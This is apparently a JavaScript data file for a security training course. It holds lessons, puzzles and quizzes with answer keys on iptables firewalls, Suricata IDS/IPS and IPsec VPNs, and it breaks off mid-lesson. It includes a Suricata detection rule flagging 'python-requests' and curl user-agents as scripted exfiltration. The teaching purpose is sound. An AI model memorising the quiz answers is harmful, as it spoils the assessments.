/* ===== Level 2 · Core Security ===== */
"use strict";
SEC_LEVELS.push({
  "id": "l2",
  "num": 2,
  "name": "Core Security",
  "tag": "Intermediate",
  "modules": [
    {
      "id": "netsec",
      "title": "Network Defense",
      "code": "DEF",
      "skill": "Read iptables rulesets and Suricata alerts on a perimeter box and decide what is exposed, what is only detected, and what to change first.",
      "blurb": "Rulesets, detection engines, tunnels, segments and wireless; the network layer.",
      "tags": "firewall iptables nftables stateful ids ips suricata vpn ipsec ike esp split tunnel vlan segmentation zero trust wifi wpa2 wpa3 evil twin",
      "subs": [
        {
          "id": "firewalls",
          "title": "Firewalls & packet filtering",
          "mins": 11,
          "puzzle": {
            "q": "A teammate proves the artifact's ruleset is 'inconsistent': he sends one packet to port 445 and watches it accepted, one to port 22 from an unknown IP and watches it dropped, and one to port 22 from 203.0.113.9 and watches it accepted. He concludes the box has no coherent policy. Which single iptables flag, run between each test, would have shown him all three verdicts came from three different rules; and why does that flip his conclusion?",
            "hint": "A verdict is not a policy; the per-rule packet counter is.",
            "answer": "iptables -L INPUT -v --line-numbers shows each rule's packet and byte counters. His three packets matched three different lines; the 445 ACCEPT, the blanket 22 DROP, and the management-subnet ACCEPT; so the ruleset is exactly as scoped as it reads. Per-rule counters turn 'it works' into 'which rule decided', which is the entire discipline of reading a ruleset; verdict-sampling without counters reconstructs policy badly."
          },
          "analogy": {
            "model": "A ruleset is a buffet line with one head server holding a checklist: each dish walks the line, and the server stops at the first station whose sign matches the dish and makes the call. Once the call is made, the rest of the line is invisible to that dish.",
            "breaks": "The buffet server judges each dish fresh; a firewall also remembers that a reply to an already-allowed conversation deserves a pass with no line of its own; conntrack memory no buffet has, which is why the ESTABLISHED rule sits above everything. And the checklist's order is invisible to the dishes themselves: a packet never learns which rule decided it, so anyone reconstructing policy from verdicts alone (like the teammate in the puzzle) is reverse-engineering a list they cannot see."
          },
          "practice": {
            "worked": "Trace a NEW TCP packet to port 443 from 198.51.100.7 through the artifact ruleset, narrating each comparison: rule 1 ESTABLISHED,RELATED? New connection, no match. Rule 2 dport 443? Match; ACCEPT, stop reading. Rules 3 through 6 were never consulted for this packet; that is what first-match-wins costs you in audit questions, and why the two SSH rules and the SMB line below 443 are irrelevant to this flow.",
            "step2": "Same packet, same source; but the admin inserts '-A INPUT -p tcp --dport 443 -s 198.51.100.0/24 -j DROP' at position 2, above the 443 ACCEPT. Everything else unchanged. You only need the final verdict and the rule number that decided it.",
            "step2sol": "Dropped at the new rule 2: source inside 198.51.100.0/24, destination port 443, so it matches before the ACCEPT is ever reached. Insertion position beat the older, broader rule; position, not existence, decides.",
            "step3": "You are told rules 1-3 are verified correct. Finish the audit: for each packet, give the effective verdict and the deciding rule number; (a) established session traffic from any source; (b) new SSH from 203.0.113.200; (c) new SSH from 198.51.100.7; (d) new SMB from 198.51.100.7.",
            "step3sol": "(a) ACCEPT at rule 1, the state match; portless by design. (b) ACCEPT at rule 3, the management-subnet permit. (c) DROP at rule 4, the blanket SSH deny; the source is outside 203.0.113.0/24. (d) ACCEPT at rule 5, the audit finding: SMB is open to every source, and the subnet restriction that governs SSH gives a false sense that 445 is scoped too.",
            "blank": "Blank slate: you inherit a perimeter host with a 60-line iptables ruleset and no documentation. Write the exact procedure; commands in order plus the table you would produce (columns and one filled example row); that gives the next admin an effective-verdict map for ports 22, 80, 443 and 445 from inside and outside the network."
          },
          "critique": {
            "brief": "A teammate 'hardens' the box during a remediation window with the rules below and asks you to approve. It passes their connectivity tests. Find the flaw before you sign.",
            "code": "-P INPUT DROP\n-A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT\n-A INPUT -p tcp --dport 22 -s 203.0.113.0/24 -j ACCEPT\n-A INPUT -p tcp --dport 443 -j ACCEPT\n-A INPUT -p udp --dport 53 -j ACCEPT   # so the box can do DNS lookups",
            "fix": "The flaw is the blanket UDP 53 ACCEPT: it makes the host an open resolver reachable by anyone; free reflection and amplification capacity for DDoS operators, and a contradiction of restrict-to-need. The broken assumption is that a DNS CLIENT must accept inbound 53 from the world: a resolver only needs outbound 53 plus the ESTABLISHED state rule (or permits scoped to its specific upstream resolvers). Fix: delete the rule and rely on conntrack for replies, or scope it with -s to the resolvers actually used, then confirm lookups still work."
          },
          "intro": "<p>A <strong>firewall</strong> decides which network packets get through and which get dropped. Rules are checked from top to bottom, and the <strong>first match wins</strong>. A good ruleset starts with a default-deny policy, allows return traffic for existing connections, and locks down admin ports like SSH to specific subnets.</p>",
          "explain": "<div class=\"explain\"><h4>How stateful firewall rules work</h4><p>A <strong>stateful firewall</strong> tracks active connections in a state table. When you allow <code>ESTABLISHED,RELATED</code> near the top, replies to connections your server already started pass right through without needing extra rules. Everything else is checked line by line until a rule matches, or it hits the default policy (<code>-P INPUT DROP</code>).</p><h4>Why rule order matters</h4><ul><li><strong>First match wins</strong>: if a broad <code>ACCEPT</code> rule sits above a specific <code>DROP</code> rule, the drop rule never runs.</li><li><strong>Default deny</strong>: set <code>INPUT DROP</code> so any port you forgot to mention is blocked automatically.</li><li><strong>Restrict admin ports</strong>: never open SSH (22) or RDP (3389) to <code>0.0.0.0/0</code>. Limit them to a bastion host or VPN subnet.</li></ul><h4>Common traps</h4><ul><li>Adding a <code>DROP</code> rule at the bottom after an earlier broad <code>ACCEPT</code> does nothing.</li><li>Forgetting the <code>ESTABLISHED,RELATED</code> rule breaks outbound downloads and DNS replies because return packets get dropped.</li></ul></div>",
          "simple": {
            "title": "First match wins",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">RULE 1</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">RULE 2</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">DEFAULT</text></svg>"
          },
          "artifact": {
            "caption": "iptables -S INPUT",
            "type": "terminal",
            "body": "-P INPUT DROP\n-A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT\n-A INPUT -p tcp --dport 443 -j ACCEPT\n<span class=\"hl\">-A INPUT -p tcp --dport 22 -s 203.0.113.0/24 -j ACCEPT</span>\n-A INPUT -p tcp --dport 22 -j DROP\n-A INPUT -p tcp --dport 445 -j ACCEPT",
            "notes": "<p><span class=\"an\">Read</span>Default DROP, established flows allowed, SSH restricted to one management subnet; that's a competent baseline. The last line <strong>accepts SMB/445 from anywhere</strong>, which contradicts the story the first four rules tell and is the audit finding.</p>"
          },
          "diagram": {
            "title": "Packet path through a stateful firewall",
            "svg": "<svg viewBox=\"0 0 720 160\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"50\" width=\"130\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"85\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">packet in</text><line x1=\"150\" y1=\"72\" x2=\"250\" y2=\"72\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"250,72 240,67 240,77\" fill=\"hsl(217 32% 30%)\"/><rect x=\"250\" y=\"40\" width=\"200\" height=\"64\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"350\" y=\"66\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">conntrack table</text><text x=\"350\" y=\"86\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">ESTABLISHED,RELATED?</text><line x1=\"450\" y1=\"72\" x2=\"550\" y2=\"72\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"550,72 540,67 540,77\" fill=\"hsl(217 32% 30%)\"/><rect x=\"550\" y=\"50\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"625\" y=\"77\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">ruleset top-down</text></svg>"
          },
          "recall": "First match wins, so rule order is policy. Use default DROP, allow established/related return traffic, and restrict admin ports to trusted subnets.",
          "quiz": [
            {
              "q": "In the artifact ruleset, which line should you flag in an audit and why?",
              "o": [
                "The ESTABLISHED,RELATED accept; stateful rules are deprecated",
                "The 445/ANY accept; SMB exposed broadly contradicts the restricted-SSH baseline",
                "The default DROP policy; default-deny breaks inbound services",
                "The SSH subnet rule; management ports must be open for break-glass"
              ],
              "a": 1,
              "why": "Everything else is a coherent baseline; 445 open to the internet (or LAN-wide) is the classic wormable exposure (EternalBlue).",
              "d": {
                "0": "Stateful ESTABLISHED rules are the opposite of deprecated; they are the baseline that lets every other line stay narrow. The trap is reading 'state matching' as legacy complexity; check what each option assumes about the baseline before ranking findings.",
                "2": "Default DROP is the strongest posture a chain can have, and it breaks no inbound service that an explicit permit does not grant. A finding must be a line that CONTRADICTS the story the rest tell; the policy contradicts nothing.",
                "3": "Break-glass access argues for a narrow, monitored management path; which is exactly what the SSH-subnet rule is. The rule as written implements the baseline; keep looking for the line that does not fit."
              }
            },
            {
              "q": "A new admin appends an SSH-allow for a second subnet at the bottom, after '-A INPUT -p tcp --dport 22 -j DROP'. What happens?",
              "ctx": "-A INPUT -p tcp --dport 22 -s 203.0.113.0/24 -j ACCEPT\n-A INPUT -p tcp --dport 22 -j DROP\n-A INPUT -p tcp --dport 22 -s 198.51.100.0/24 -j ACCEPT   # new",
              "o": [
                "Both subnets get SSH; rules are evaluated in parallel",
                "The new subnet is shadowed; the earlier DROP matches first, so it never applies",
                "iptables reorders rules by specificity automatically",
                "The new rule fails to load because DROP terminates the chain"
              ],
              "a": 1,
              "why": "First-match-wins means the blanket DROP above shadows the new allow; the classic ordering mistake.",
              "d": {
                "0": "Rules are walked strictly one at a time, top-down; parallel evaluation would make ordering meaningless and this entire bug class would not exist. The question is which MATCHING rule comes first in the list.",
                "2": "iptables never reorders by specificity; that convenience exists in policy compilers and some cloud abstractions, not in netfilter's linear walk. If it did, the shadowed-allow bug would be impossible to write.",
                "3": "A DROP matches and ends the walk for THAT packet at THAT moment; it does not abort loading the ruleset. Later rules load fine and simply wait for packets that reach them first; separate runtime evaluation from parse-time validity."
              }
            },
            {
              "q": "You must block C2 beacons from already-compromised hosts. Which firewall change actually helps?",
              "o": [
                "Tighten inbound port 443 to known CDN ranges",
                "Add egress filtering limiting outbound destinations and alerting on unusual flows",
                "Enable SYN cookies on the perimeter",
                "Switch the default INPUT policy to ACCEPT and filter by process"
              ],
              "a": 1,
              "why": "Beacons are outbound; only egress control touches them. SYN cookies are a flood defense, and netfilter matches flows, not processes.",
              "d": {
                "0": "Beacons leave the network; they do not arrive. Tightening inbound 443 shapes the wrong direction of flow entirely; direction is the first thing to fix in any beacon question.",
                "2": "SYN cookies defend the half-open connection table against floods; a beacon is a fully established outbound conversation and never touches that fight. Match the countermeasure to the resource actually under stress.",
                "3": "Netfilter matches addresses, ports, interfaces and states; not process names; and switching the policy to ACCEPT is a loosening, not a control. The word 'process' is the tell that the option is describing a different tool."
              }
            },
            {
              "q": "The artifact's first rule accepts ESTABLISHED,RELATED without listing any port; a rule that only works because of the connection-tracking table. Conntrack learns a flow is established from the TCP three-way handshake you met in l1 networking. Which handshake packet flips a conntrack entry from NEW to ESTABLISHED, and why that packet and not an earlier one?",
              "o": [
                "The client's SYN; the first packet creates the entry, already established",
                "The server's SYN-ACK; a reply proves both sides intend to talk",
                "The client's final ACK completing the handshake; only then has conntrack seen proof of a genuine bidirectional exchange",
                "The first data packet; conntrack trusts a flow only after payload crosses"
              ],
              "a": 2,
              "why": "Netfilter marks the TCP flow ESTABLISHED when the handshake's completing ACK is seen: SYN alone would let spoofed half-open floods masquerade as sessions, and the SYN-ACK is only the server's intent. The completed circuit is the proof the portless reply-rule stands on.",
              "d": {
                "0": "The SYN creates the table entry as NEW; treating one packet as an established session is exactly the property SYN floods exploit, so conntrack deliberately waits. Ask what the firewall knows about the SERVER's side before trusting the flow.",
                "1": "At that point each side has sent one packet, and spoofed or reflected SYN-ACKs are cheap. One more packet completes the proof, and conntrack wants the completed circuit.",
                "3": "Payload-based confirmation sounds rigorous but is wrong on both ends: conntrack is a transport-layer mechanism that never inspects payload, and it must classify flows BEFORE data arrives for the state rule to admit the reply. Watch the handshake, not the bytes."
              }
            }
          ]
        },
        {
          "id": "ids",
          "title": "IDS vs IPS",
          "mins": 11,
          "puzzle": {
            "q": "An analyst tunes the artifact's user-agent rule to also fire on curl, and alerts triple overnight; mostly the backup server at 10.2.4.51. To silence the noise she DELETES the rule. A week later an auditor asks for evidence that scripted exfiltration toward 203.0.113.9 would have been detected, and she has nothing to show. What did deleting the rule destroy that a pass rule would have preserved?",
            "hint": "Detection and reaction are two separate decisions; you can decline the second without abandoning the first.",
            "answer": "The rule was the evidence-producing mechanism: with it in place, every matching flow leaves an eve.json record even when the action is 'allowed'. A pass rule scoped to the backup host's IP keeps the sensor LOGGING that traffic while exempting one known-good source from alerting; deletion removed coverage in order to buy quiet, which is the exact trade the lesson warns against; the auditor's question is answerable only while records exist."
          },
          "analogy": {
            "model": "An IDS is the security camera on the bank lobby wall: it records everything and a guard reviews the footage later, but it cannot tackle the robber mid-heist. An IPS is the guard standing in the doorway.",
            "breaks": "A camera sees whatever light reaches the lens; a network sensor sees only the copies it is fed; a misconfigured SPAN or an oversubscribed mirror produces footage with holes nobody notices were there. And the doorway guard has costs the camera never carries: stop every customer to check receipts and the bank loses business, which is why inline placement brings throughput budgets, single-point-of-failure risk and fail-open bypass cards that pure detection never worries about."
          },
          "practice": {
            "worked": "Walk the artifact alert field by field: alert.action 'allowed' plus a flow record proves the sensor observed and passed the flow; IDS mode, not inline. signature_id 2024512 ties the alert to local.rules. The http block shows a python-requests user-agent POSTing to /api/export on 203.0.113.9; the pattern of scripted exfiltration, or of a cron job calling an API. Narrate which field answers which question: capability, match, and destination.",
            "step2": "You may change ONE thing about the sensor DEPLOYMENT; not the rule; to gain prevention. What do you move, and what new operational obligation arrives with it?",
            "step2sol": "Move the sensor inline (IPS mode) on the monitored path; now drop and reset actions are physically possible. The obligation: the sensor is now a single point of failure, so you must budget throughput at peak with inspection enabled and prove the fail-open bypass works during a maintenance window before trusting it.",
            "step3": "You have decided to stay in IDS mode and add 'pass http $HOME_NET 10.2.4.51 any -&gt; $EXTERNAL_NET any (sid:1000001;)'. Half done; finish it: state exactly what changes for (a) the backup host's flows and (b) every other host's flows, and name the one danger of a pass rule written too broadly.",
            "step3sol": "(a) The backup host's matching traffic is still recorded (action allowed) but no longer alerts; the noise is gone and the evidence remains. (b) All other hosts alert exactly as before; nothing else changed. The danger: pass rules evaluate ABOVE alert rules; the same first-match ordering as firewalls; so an overly wide pass (missing port or host scope) silently blinds the sensor to real exfiltration from other hosts.",
            "blank": "Blank slate: your sensor watches a /24 with three critical servers and 200 workstations, and one signature generates 90% of the queue. Write the tuning procedure; rule edits, the test method that proves other detections still fire, and the evidence pack you keep; that reduces noise without reducing coverage, and state how you would demonstrate coverage to an auditor afterwards."
          },
          "critique": {
            "brief": "A teammate 'fixes' the noisy user-agent alert as below and celebrates a quiet queue. The next exfiltration is missed. Find the conceptual flaw.",
            "code": "# local.rules; the 'tuned' rule\n<span class=\"err\">drop http $HOME_NET any -&gt; $EXTERNAL_NET any (msg:\"ET SUSP anomalous user-agent\";</span>\n<span class=\"err\">threshold:type limit, track by_src, count 1, seconds 3600; sid:2024512; rev:4;)</span>\n# comment: \"limits the backup-server noise to one alert per hour\"",
            "fix": "Two compounding flaws: the rule still hangs off a SPAN port, so the drop action changes nothing; and the threshold LIMITS ALERTS, not detection; after the first match per source per hour, later matches stop surfacing at all, so the analyst loses visibility she believes she kept. The broken assumption is that alert volume equals event volume. Fix: keep the alert action, add a narrowly scoped pass rule for the backup host's IP, and verify in eve.json that other hosts' flows still produce alert records every hour."
          },
          "intro": "<p>An <strong>IDS</strong> (Intrusion Detection System) watches a copy of network traffic and raises alerts. An <strong>IPS</strong> (Intrusion Prevention System) sits directly inline and can drop bad packets in real time. That power comes with a trade-off: a noisy rule in an IDS wastes analyst time, while the same noisy rule in an IPS breaks production.</p>",
          "explain": "<div class=\"explain\"><h4>IDS vs. IPS</h4><ul><li><strong>IDS (Detection)</strong>: receives mirrored traffic (TAP or SPAN port). It cannot block traffic, so a false positive only creates an alert.</li><li><strong>IPS (Prevention)</strong>: sits inline in the traffic path. It can drop or reset malicious traffic immediately, but a bad rule blocks real users or monitoring scripts.</li></ul><h4>Signature vs. anomaly detection</h4><p><strong>Signature-based</strong> rules (like Suricata or Snort) match known bad patterns such as suspicious HTTP User-Agents or exploit payloads. They are fast and accurate for known attacks, but miss brand-new ones. <strong>Anomaly-based</strong> detection flags unusual behavior compared to a baseline, catching novel attacks at the cost of more false alarms.</p><h4>Reading Suricata alerts</h4><p>In Suricata JSON logs (<code>eve.json</code>), check the <code>action</code> field: <code>\"action\": \"allowed\"</code> means the rule only alerted (IDS mode). <code>\"action\": \"blocked\"</code> means an inline IPS dropped the packet.</p><h4>Common traps</h4><ul><li>Never flip a broad alert rule straight into <code>drop</code> mode without testing it on real traffic first (for example, blocking <code>curl</code> can break health checks and CI pipelines).</li></ul></div>",
          "simple": {
            "title": "IDS sees a copy",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">TRAFFIC</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">COPY</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">ALERT</text></svg>"
          },
          "artifact": {
            "caption": "suricata local.rules + eve.json alert record",
            "type": "log",
            "body": "# /etc/suricata/rules/local.rules\nalert http $HOME_NET any -&gt; $EXTERNAL_NET any (msg:\"ET SUSP anomalous user-agent\"; flow:established,to_server; http.user_agent; content:\"python-requests\"; sid:2024512; rev:3;)\n\n# /var/log/suricata/eve.json (one alert, wrapped for reading)\n{\"timestamp\":\"2026-12-24T09:41:22.31Z\",\"event_type\":\"alert\",\n \"src_ip\":\"10.2.4.51\",\"src_port\":51882,\n \"dest_ip\":\"203.0.113.9\",\"dest_port\":443,\"proto\":\"TCP\",\n <span class=\"hl\">\"alert\":{\"action\":\"allowed\",\"signature_id\":2024512,\"severity\":2}</span>,\n \"http\":{\"http_user_agent\":\"python-requests/2.28.1\",\"url\":\"/api/export\"}}",
            "notes": "<p><span class=\"an\">Read</span>The rule fires on a scripting user-agent leaving the network; common for scripted exfiltration, but also for cron jobs calling APIs. <code>action:\"allowed\"</code> is the tell: the engine <strong>detected and passed</strong> the flow, so this sensor runs in IDS mode, not inline IPS.</p>"
          },
          "diagram": {
            "title": "Where an IPS sits vs an IDS",
            "svg": "<svg viewBox=\"0 0 720 200\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"30\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"75\" y=\"57\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">internet</text><line x1=\"130\" y1=\"52\" x2=\"180\" y2=\"52\" stroke=\"hsl(217 32% 30%)\"/><circle cx=\"180\" cy=\"52\" r=\"4\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"180\" y1=\"52\" x2=\"230\" y2=\"52\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"230,52 220,47 220,57\" fill=\"hsl(217 32% 30%)\"/><rect x=\"230\" y=\"30\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"305\" y=\"57\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">IPS (inline)</text><line x1=\"380\" y1=\"52\" x2=\"440\" y2=\"52\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"440,52 430,47 430,57\" fill=\"hsl(217 32% 30%)\"/><rect x=\"440\" y=\"30\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"515\" y=\"57\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">protected hosts</text><line x1=\"180\" y1=\"52\" x2=\"180\" y2=\"140\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"180\" y1=\"140\" x2=\"230\" y2=\"140\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"230,140 220,135 220,145\" fill=\"hsl(217 32% 30%)\"/><rect x=\"230\" y=\"118\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"305\" y=\"145\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">IDS (span/tap)</text><line x1=\"380\" y1=\"140\" x2=\"440\" y2=\"140\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"440,140 430,135 430,145\" fill=\"hsl(217 32% 30%)\"/><rect x=\"440\" y=\"118\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"515\" y=\"145\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">SIEM alerts</text></svg>"
          },
          "recall": "IDS watches a copy and alerts; IPS sits inline and blocks. Tune rules in alert mode before enabling drop mode so you do not break production.",
          "quiz": [
            {
              "q": "In the artifact's eve.json record, which field tells you the sensor could not have blocked this flow?",
              "o": [
                "severity; a value of 2 marks the rule as information-only",
                "action; \"allowed\" means the engine observed the flow and passed it",
                "flow_id; only flows without a flow_id can be blocked",
                "signature_id; SIDs above 2000000 are always alert-only"
              ],
              "a": 1,
              "why": "action is the deployment-mode tell: allowed means detect-only. Severity ranks alerts, and SIDs carry no mode semantics.",
              "d": {
                "0": "Severity ranks how bad the matched event is, not what the sensor could do about it; a severity-1 alert from a mirror port is still just an alert. Deployment mode lives in a different field entirely.",
                "2": "flow_id is bookkeeping: it groups the records belonging to one flow, and every flow gets one whether the sensor can block or not. The tell you need describes an ACTION, not an identifier.",
                "3": "SID ranges are an authoring convention (local rules, emerging-threats sets), not capability metadata; an alert-only sensor and an inline sensor share the same rule numbering. Rule numbers never encode deployment mode."
              }
            },
            {
              "q": "You move a sensor from a SPAN port to inline between the core switch and the edge router. What do you gain and what new risk arrives?",
              "o": [
                "You gain packet capture fidelity but lose visibility into east-west traffic",
                "You gain the ability to drop packets, but an inline failure can take the link down",
                "You gain signature updates automatically, but rule tuning becomes impossible",
                "You gain TLS inspection without deploying certificates"
              ],
              "a": 1,
              "why": "Inline placement is what makes prevention possible; and makes the sensor a single point of failure that needs a bypass or fail-open design.",
              "d": {
                "0": "Capture fidelity is a tap-versus-SPAN question, not an inline-versus-mirror one; and moving one path inline does not erase your ability to mirror east-west traffic elsewhere. The two axes (how you copy, what you can do) are independent.",
                "2": "Rule tuning difficulty is identical in both positions; the same ruleset loads either way, and nothing links physical placement to signature updates. Ask what PHYSICALLY changes when the sensor sits in the packet path.",
                "3": "TLS inspection requires explicit machinery; certificates, or pass-through by SNI; in every mode; mirroring or inlining the sensor decrypts nothing by itself. The word 'automatically' is the giveaway."
              }
            },
            {
              "q": "Your IDS floods the queue with python-requests alerts, and the source is the legitimate backup server. Best fix?",
              "o": [
                "Raise the rule severity to 1 so analysts notice it more",
                "Add a pass rule or threshold exception for the backup host's IP",
                "Delete the rule; scripting user-agents are never suspicious",
                "Switch the sensor from IDS to IPS mode to silence duplicates"
              ],
              "a": 1,
              "why": "A targeted pass/threshold keeps detection for every other host. Deleting or severity-thumping trades signal for quiet.",
              "d": {
                "0": "Raising severity makes the noise louder and more expensive, the opposite of the goal; and it corrupts the impact ranking that the triage lesson depends on. Match the fix to the goal: quiet without coverage loss.",
                "2": "'Never suspicious' destroys coverage with one stroke; scripted user-agents from unexpected hosts are a textbook exfil pattern, which is why the rule exists. The fix must keep the detection for every other source.",
                "3": "Switching to IPS mode changes capability, not volume; the same rule still fires the same number of times, and inline placement adds bypass and throughput risks you do not need to solve an alert-noise problem. Fix the ruleset, not the deployment."
              }
            },
            {
              "q": "In l1's crypto lesson you verified a downloaded file by comparing its SHA-256 digest against a known-good value. Signature-based IDS applies a cousin of that idea to traffic. Map the analogy precisely: what corresponds to the digest, and where does the analogy break?",
              "o": [
                "A signature is a byte-for-byte hash of the traffic; identical traffic matches, so attackers cannot vary payloads",
                "A signature digests the whole session into one value; a mismatch means intrusion",
                "A signature is a fixed pattern that must APPEAR inside the traffic; closer to checking a file for a known watermark than comparing a whole-file digest, which is exactly why splitting or encoding a payload can evade it",
                "Signatures and hashes are the same mechanism applied at different OSI layers"
              ],
              "a": 2,
              "why": "Content signatures match authored substrings and protocol fields, not whole-object digests; so the match survives payload variation the signature did not anticipate, and attackers evade by changing the bytes around or inside the pattern. That gap is precisely the space anomaly detection exists to cover.",
              "d": {
                "0": "Exact byte-identity is far too brittle to ship; real signatures carry wildcards, field matches and offsets, and real attackers vary payloads constantly. If byte-identity were required, no signature would ever fire on an obfuscated exploit.",
                "1": "Whole-session digests resemble statistical anomaly profiles, not signatures; and 'mismatch means intrusion' is the anomaly engine's noisy claim, not the signature engine's precise one. Keep the two detection styles separate or you will tune the wrong one.",
                "3": "Shared purpose, different mechanism: a hash digests an entire object into a fixed-size value; a signature is a human-authored pattern matched against chosen bytes or fields. Confusing them hides the exact reason evasion works against one and not the other."
              }
            }
          ]
        },
        {
          "id": "vpn",
          "title": "VPNs & tunnels",
          "mins": 10,
          "puzzle": {
            "q": "The artifact shows ESTABLISHED and an INSTALLED selector 10.10.0.0/16 === 10.20.0.0/16. A branch engineer insists the tunnel is misconfigured because the line 'esp=aes256gcm16-sha256!' 'couples an integrity algorithm with GCM, which is redundant or invalid'. The tunnel carries traffic without errors. Who is confused, and what does the trailing '!' actually assert?",
            "hint": "AEAD ciphers carry their own integrity; a proposal line is a list of acceptable combinations, not one bundle.",
            "answer": "The engineer is wrong on both counts. AES-GCM is an AEAD mode with built-in authentication, so listing SHA-256 alongside it is belt-and-braces proposal syntax (the PRF/integrity field), not an error; and the '!' marks the proposal as STRICT: only these exact algorithms may be negotiated, nothing added or substituted. The tunnel works because both ends accept the proposal; his misreading of proposal syntax was the only thing that ever looked broken."
          },
          "analogy": {
            "model": "A site-to-site VPN is an armored-truck contract between two warehouses: the depots verify each other's credentials and agree on the route (IKE), the contract lists exactly which shipments it covers (traffic selectors), and sealed containers move between the listed addresses (ESP).",
            "breaks": "The armored truck carries only what the contract names; a shipment to a third address never enters an armored truck no matter how good the drivers are, which is the missing-subnet selector failure in the artifact. And the contract metaphor hides split tunneling: a real truck cannot take the highway for some packages and the side roads for others, but a VPN client routes per-destination, so flows to non-contract destinations silently leave by the client's own link, outside all corporate oversight."
          },
          "practice": {
            "worked": "Diagnose from the artifact top-down: ESTABLISHED proves phase 1 succeeded; identity and crypto negotiation are fine, so stop suspecting them. Read the INSTALLED line: CHILD SA {2} with ESP SPIs c4a19e02/7d31b8af and selectors 10.10.0.0/16 === 10.20.0.0/16. A packet from 10.10.3.5 to 10.20.7.2 falls inside both sides, so it rides this SA. Narrate which line answers which doubt: authentication, algorithm agreement, and scope.",
            "step2": "Same packet, same selectors; but a gateway capture shows it leaving the physical interface in cleartext toward the branch. The artifact is unchanged. You only need the single most likely cause and the one output you would re-read next.",
            "step2sol": "The SA and selectors are correct, so the failure is ROUTING INTO the SA: an installed CHILD SA does not guarantee the FIB sends matching traffic through the XFRM policy. Re-read the INSTALLED line together with 'ip xfrm policy' and the route table on the gateway; the lesson's phrase is 'tunnel up is not traffic in'.",
